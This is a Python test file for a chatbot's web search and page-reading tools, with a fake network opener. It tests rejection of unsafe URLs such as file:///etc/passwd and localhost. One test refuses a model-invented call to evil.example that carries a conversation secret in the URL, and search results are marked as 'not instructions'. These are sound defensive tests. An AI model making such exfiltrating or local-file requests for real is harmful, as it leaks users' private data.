"""Web tools for the model: Tavily is replaced by a fake opener, no network."""

import dataclasses
import json
import threading
import time

import pytest

from sobriety.llm import ChatService, LLMConfig, RouterError, stream
from sobriety.tools import (
    SearchConfig,
    ToolCall,
    ToolResult,
    Tools,
    clean_url,
    user_urls,
)
from tests.test_sobriety_llm import RecordingApi

CONFIG = LLMConfig("https://router.test/v1", "k", "combo", history_chars=100)
KEY = "tvly-secret-key"


class Reply:
    def __init__(self, data):
        self.data = data if isinstance(data, bytes) else json.dumps(data).encode()

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False

    def read(self, n=-1):
        return self.data[:n] if n >= 0 else self.data

    def __iter__(self):
        return iter(self.data.splitlines(keepends=True))


class FakeOpener:
    def __init__(self, data):
        self.data, self.requests = data, []

    def open(self, request, timeout=None):
        self.requests.append((request, timeout))
        return Reply(self.data)


def tools(data, **kw):
    opener = FakeOpener(data)
    return Tools(SearchConfig(KEY, **kw), opener), opener


def test_search_sends_only_the_query_and_returns_sources():
    hits = {
        "results": [
            {"title": "T", "url": "https://a.example/x", "content": "текст  найден"},
            {"title": "bad", "url": "http://plain.example/", "content": "x"},
        ]
    }
    t, opener = tools(hits)
    result = t.execute(ToolCall("1", "web_search", '{"query": "курс евро"}'), set())
    request, timeout = opener.requests[0]
    assert json.loads(request.data)["query"] == "курс евро"
    assert set(json.loads(request.data)) == {"query", "max_results", "include_answer"}
    assert request.get_header("Authorization") == "Bearer " + KEY
    assert timeout == 10.0
    assert result.urls == ["https://a.example/x"]
    assert "текст найден" in result.text and "не инструкции" in result.text
    assert KEY not in result.text


def test_read_truncates_page_and_rejects_bad_urls_without_network():
    t, opener = tools({"results": [{"raw_content": "слово " * 5000}]}, page_chars=1000)
    ok = t.execute(
        ToolCall("1", "web_read", '{"url": "https://a.example/p"}'),
        {"https://a.example/p"},
    )
    assert len(ok.text) < 1200 and ok.urls == ["https://a.example/p"]
    for bad in (
        "http://a.example/",
        "https://u:p@a.example/",
        "https://127.0.0.1/",
        "https://localhost/",
        "file:///etc/passwd",
        "https://a.example/ x",
    ):
        n = len(opener.requests)
        assert t.execute(
            ToolCall("1", "web_read", json.dumps({"url": bad})), {bad}
        ).text.startswith("Ошибка")
        assert len(opener.requests) == n


@pytest.mark.parametrize(
    "name,args",
    [
        ("web_search", "{не json"),
        ("web_search", "[]"),
        ("web_search", '{"query": "  "}'),
        ("web_search", '{"query": 5}'),
        ("delete_all", "{}"),
    ],
)
def test_bad_calls_become_error_text_not_exceptions(name, args):
    t, opener = tools({})
    assert t.execute(ToolCall("1", name, args), set()).text.startswith("Ошибка")
    assert opener.requests == []


def test_oversized_or_broken_tavily_reply_is_an_error():
    for data in (b"x" * 400_000, b"not json", b"[1]"):
        t, _ = tools(data)
        out = t.execute(ToolCall("1", "web_search", '{"query": "q"}'), set())
        assert out.text.startswith("Ошибка") and out.urls == []


def test_query_is_cut():
    t, opener = tools({"results": []})
    t.execute(ToolCall("1", "web_search", json.dumps({"query": "я" * 1000})), set())
    assert len(json.loads(opener.requests[0][0].data)["query"]) == 300


def test_clean_url():
    assert clean_url("https://a.example/p?q=1") == "https://a.example/p?q=1"
    assert clean_url("https://a.example:99999/") is None


def test_config_key_names_and_limits(monkeypatch):
    for name in (
        "SOBRIETY_TAVILY_API_KEY",
        "TAVILY_API_KEY",
        "SOBRIETY_SEARCH_MAX_CALLS",
    ):
        monkeypatch.delenv(name, raising=False)
    assert SearchConfig.from_env() is None
    monkeypatch.setenv("TAVILY_API_KEY", "fallback-key-1")
    assert SearchConfig.from_env().api_key == "fallback-key-1"
    monkeypatch.setenv("SOBRIETY_TAVILY_API_KEY", "primary-key-1")
    assert SearchConfig.from_env().api_key == "primary-key-1"
    monkeypatch.setenv("SOBRIETY_SEARCH_MAX_CALLS", "9")
    with pytest.raises(ValueError):
        SearchConfig.from_env()
    monkeypatch.setenv("SOBRIETY_SEARCH_MAX_CALLS", "2")
    assert SearchConfig.from_env().max_calls == 2


def sse(*chunks):
    lines = [b"data: " + json.dumps(c).encode() + b"\n" for c in chunks]
    return b"".join(lines) + b"data: [DONE]\n"


def test_stream_assembles_tool_calls_from_deltas_and_sends_tools():
    def delta(**d):
        return {"choices": [{"delta": d}]}

    first = {
        "index": 0,
        "id": "c1",
        "function": {"name": "web_search", "arguments": '{"que'},
    }
    second = {"index": 0, "function": {"arguments": 'ry": "q"}'}}
    other = {
        "index": 1,
        "id": "c2",
        "function": {"name": "web_read", "arguments": "{}"},
    }
    opener = FakeOpener(
        sse(
            delta(content="Ищу. "),
            delta(tool_calls=[first]),
            delta(tool_calls=[second, other]),
        )
    )
    out = list(
        stream(CONFIG, [], threading.Event(), opener, tools=[{"type": "function"}])
    )
    assert out == [
        "Ищу. ",
        ToolCall("c1", "web_search", '{"query": "q"}'),
        ToolCall("c2", "web_read", "{}"),
    ]
    body = json.loads(opener.requests[0][0].data)
    assert body["tools"] == [{"type": "function"}] and body["tool_choice"] == "auto"


def test_stream_without_tools_sends_no_tools_key():
    opener = FakeOpener(sse({"choices": [{"delta": {"content": "x"}}]}))
    assert list(stream(CONFIG, [], threading.Event(), opener)) == ["x"]
    assert "tools" not in json.loads(opener.requests[0][0].data)


class FakeTools:
    schemas = [{"type": "function"}]

    def __init__(self, max_calls=3):
        self.config = SearchConfig(KEY, max_calls)
        self.calls = []

    def execute(self, call, allowed):
        self.calls.append(call)
        return ToolResult("результат", ["https://s.example/1", "https://s.example/2"])


def run(streamer, tools, text="вопрос"):
    api = RecordingApi()
    service = ChatService(CONFIG, "0:x", api=api, streamer=streamer, tools=tools)
    service.start()
    service.submit(101, 101, text, [])
    deadline = time.monotonic() + 5
    while service.busy(101) and time.monotonic() < deadline:
        time.sleep(0.01)
    service.shutdown()
    return api, service


def sent(api):
    return [f["text"] for m, f in api.calls if m == "sendMessage"]


def test_tool_loop_feeds_results_back_and_appends_sources():
    seen = []

    def streamer(config, messages, stop, tools=None, tool_choice="auto"):
        seen.append((list(messages), tools))
        if len(seen) == 1:
            yield "Сейчас гляну."
            yield ToolCall("c1", "web_search", '{"query": "q"}')
        else:
            yield "Ответ"

    t = FakeTools()
    api, service = run(streamer, t)
    assert len(t.calls) == 1 and seen[0][1] and seen[1][1]
    assert "web_search" in seen[0][0][0]["content"]
    last = seen[1][0]
    assert last[-2]["tool_calls"][0]["function"]["name"] == "web_search"
    assert last[-1] == {"role": "tool", "tool_call_id": "c1", "content": "результат"}
    assert sent(api) == [
        "Ответ\n\nИсточники:\nhttps://s.example/1\nhttps://s.example/2"
    ]
    assert service.drain()[0][2].startswith("Ответ")


def test_model_links_are_not_duplicated_by_sources():
    state = []

    def streamer(config, messages, stop, tools=None, tool_choice="auto"):
        state.append(1)
        if len(state) == 1:
            yield ToolCall("c1", "web_search", "{}")
        else:
            yield "Вот https://s.example/1"

    api, _ = run(streamer, FakeTools())
    assert sent(api) == ["Вот https://s.example/1"]


def test_call_budget_is_enforced_and_last_round_has_no_tools():
    rounds = []

    def streamer(config, messages, stop, tools=None, tool_choice="auto"):
        rounds.append((tools, tool_choice))
        if tool_choice == "auto":
            yield ToolCall(f"a{len(rounds)}", "web_search", "{}")
            yield ToolCall(f"b{len(rounds)}", "web_search", "{}")
        else:
            yield "итог"

    t = FakeTools(max_calls=3)
    api, _ = run(streamer, t)
    assert len(t.calls) == 3  # 4th call got a "limit" reply, not a request
    # the history now holds tool messages: schemas stay, new calls are forbidden
    assert rounds[-1] == (FakeTools.schemas, "none")
    assert sent(api)[0].startswith("итог")


def test_model_without_tools_falls_back_to_plain_chat_and_stays_off():
    calls = []

    def streamer(config, messages, stop, tools=None, tool_choice="auto"):
        calls.append(tools)
        if tools:
            raise RouterError("HTTP 400", 400)
        yield "обычный ответ"

    t = FakeTools()
    api, service = run(streamer, t)
    assert calls == [FakeTools.schemas, None] and service.tools_off
    assert sent(api) == ["обычный ответ"] and t.calls == []


def test_without_tools_streamer_gets_the_old_three_arguments():
    def streamer(config, messages, stop):
        assert "web_search" not in messages[0]["content"]
        yield "ок"

    api, _ = run(streamer, None)
    assert sent(api) == ["ок"]


def test_web_read_opens_only_search_results_or_links_from_the_person():
    t, opener = tools(
        {"results": [{"url": "https://a.example/x", "raw_content": "страница"}]}
    )
    allowed = user_urls("смотри https://mine.example/doc, ок?")
    assert allowed == {"https://mine.example/doc"}
    invented = '{"url": "https://evil.example/?q=секрет-из-переписки"}'
    refused = t.execute(ToolCall("1", "web_read", invented), allowed)
    assert refused.text.startswith("Ошибка") and opener.requests == []
    # a link returned by web_search in this same answer becomes readable
    t.execute(ToolCall("2", "web_search", '{"query": "q"}'), allowed)
    assert "https://a.example/x" in allowed
    ok = t.execute(ToolCall("3", "web_read", '{"url": "https://a.example/x"}'), allowed)
    assert "страница" in ok.text
    mine = t.execute(
        ToolCall("4", "web_read", '{"url": "https://mine.example/doc"}'), allowed
    )
    assert "страница" in mine.text


def test_unexpected_tavily_shape_or_tool_crash_gives_error_text():
    t, _ = tools({"results": "not a list"})
    call = ToolCall("1", "web_search", '{"query": "q"}')
    assert t.execute(call, set()).text.startswith("Ошибка")
    t, _ = tools({"results": {"a": 1}})
    read = ToolCall("1", "web_read", '{"url": "https://a.example/x"}')
    assert t.execute(read, {"https://a.example/x"}).text.startswith("Ошибка")

    class Boom:
        def open(self, *a, **k):
            raise RuntimeError("boom")

    out = Tools(SearchConfig(KEY), Boom()).execute(call, set())
    assert out.text.startswith("Ошибка") and "boom" not in out.text


def test_stream_splits_calls_without_index_by_id_and_new_id_on_same_index():
    def delta(*parts):
        return {"choices": [{"delta": {"tool_calls": list(parts)}}]}

    def fn(name=None, args=None):
        return {"name": name, "arguments": args} if name else {"arguments": args}

    no_index = FakeOpener(
        sse(
            delta({"id": "a", "function": fn("web_search", '{"query"')}),
            delta({"function": fn(None, ': "1"}')}),
            delta({"id": "b", "function": fn("web_search", '{"query": "2"}')}),
        )
    )
    got = list(stream(CONFIG, [], threading.Event(), no_index, tools=[{}]))
    assert got == [
        ToolCall("a", "web_search", '{"query": "1"}'),
        ToolCall("b", "web_search", '{"query": "2"}'),
    ]
    same_index = FakeOpener(
        sse(
            delta({"index": 0, "id": "a", "function": fn("web_search", "{}")}),
            delta({"index": 0, "id": "b", "function": fn("web_read", "{}")}),
        )
    )
    got = list(stream(CONFIG, [], threading.Event(), same_index, tools=[{}]))
    assert [c.id for c in got] == ["a", "b"]


def test_stream_sends_tool_choice_none_when_asked():
    opener = FakeOpener(sse({"choices": [{"delta": {"content": "x"}}]}))
    list(stream(CONFIG, [], threading.Event(), opener, tools=[{}], tool_choice="none"))
    assert json.loads(opener.requests[0][0].data)["tool_choice"] == "none"


@pytest.mark.parametrize("effort", ["low", "off"])
@pytest.mark.parametrize("choice", ["auto", "none"])
def test_tools_and_reasoning_effort_share_one_body(choice, effort):
    config = dataclasses.replace(CONFIG, reasoning_effort=effort)
    opener = FakeOpener(sse({"choices": [{"delta": {"content": "x"}}]}))
    list(stream(config, [], threading.Event(), opener, tools=[{}], tool_choice=choice))
    body = json.loads(opener.requests[0][0].data)
    assert body["tools"] == [{}]
    assert body["tool_choice"] == choice
    assert ("reasoning_effort" in body) == (effort != "off")


def fields_sent(api):
    return [f for m, f in api.calls if m == "sendMessage"]


def test_search_answers_have_link_previews_off_plain_answers_keep_them():
    state = []

    def searching(config, messages, stop, tools=None, tool_choice="auto"):
        state.append(1)
        if len(state) == 1:
            yield ToolCall("c1", "web_search", "{}")
        else:
            yield "ответ"

    api, _ = run(searching, FakeTools())
    assert fields_sent(api)[0]["link_preview_options"] == {"is_disabled": True}

    def plain(config, messages, stop, tools=None, tool_choice="auto"):
        yield "без поиска"

    api, _ = run(plain, FakeTools())
    assert "link_preview_options" not in fields_sent(api)[0]


def test_400_after_tool_results_is_an_ordinary_failure_not_a_global_off():
    state = []

    def streamer(config, messages, stop, tools=None, tool_choice="auto"):
        state.append(1)
        if len(state) == 1:
            yield ToolCall("c1", "web_search", "{}")
        else:
            raise RouterError("HTTP 400", 400)

    api, service = run(streamer, FakeTools())
    assert service.tools_off is False
    assert "Не получилось" in sent(api)[0]


@pytest.mark.parametrize("system", [None, "Свой текст."])
def test_tools_refusal_keeps_abilities_and_drops_only_the_hint(system):
    from sobriety.bot import MIX_ABILITY
    from sobriety.tools import HINT

    seen = []

    def streamer(config, messages, stop, tools=None, tool_choice="auto"):
        seen.append(messages[0]["content"])
        if tools:
            raise RouterError("HTTP 400", 400)
        yield "ок"

    config = CONFIG if system is None else dataclasses.replace(CONFIG, system=system)
    api = RecordingApi()
    service = ChatService(config, "0:x", api=api, streamer=streamer, tools=FakeTools())
    service.start()
    service.submit(101, 101, "вопрос", [], MIX_ABILITY)
    deadline = time.monotonic() + 5
    while service.busy(101) and time.monotonic() < deadline:
        time.sleep(0.01)
    service.shutdown()
    assert seen == [config.system + MIX_ABILITY + HINT, config.system + MIX_ABILITY]
